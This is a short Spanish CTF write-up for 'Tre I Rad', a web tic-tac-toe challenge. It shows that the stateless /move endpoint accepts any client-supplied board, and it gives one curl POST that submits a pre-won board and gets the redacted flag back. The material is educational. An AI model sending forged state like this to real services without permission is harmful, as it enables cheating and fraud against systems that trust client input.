# Tre I Rad

**Categoría:** Web · **Objetivo:** `http://treirad.challs.crate.nu` · **Puntos:** 1000

Un tres en raya contra la IA del servidor que jugando legal siempre acaba en empate. La gracia es que mirando `/treirad.js` se ve que el endpoint `/move` es **totalmente stateless**: le mandas tú el tablero entero de 9 casillas y el contador `move_count`.

## 1. El fallo

El servidor comprueba que `move_count == nº de X + nº de O` y que no hay dos fichas en la misma celda, **pero no comprueba si el tablero es alcanzable legalmente ni guarda partidas anteriores**. Con mandarle una fila ganadora de `X` ya te da la flag.

![Terminal transparente (fondo waifu): mandando tablero ganado a /move](/capturas/waifu_rainy.jpg)

```console
~/ctf/tre-i-rad $ curl -s -X POST http://treirad.challs.crate.nu/move \
  -H "Content-Type: application/json" \
  -d '{"board":["X","X","X","O","O",null,null,null,null],"move_count":5}'
{"index": -1, "server_msg": "cratectf{...}"}
```

## Comprobación

Confirmado en plataforma; una única petición `POST /move` con un tablero ya ganado devuelve `cratectf{...}`.
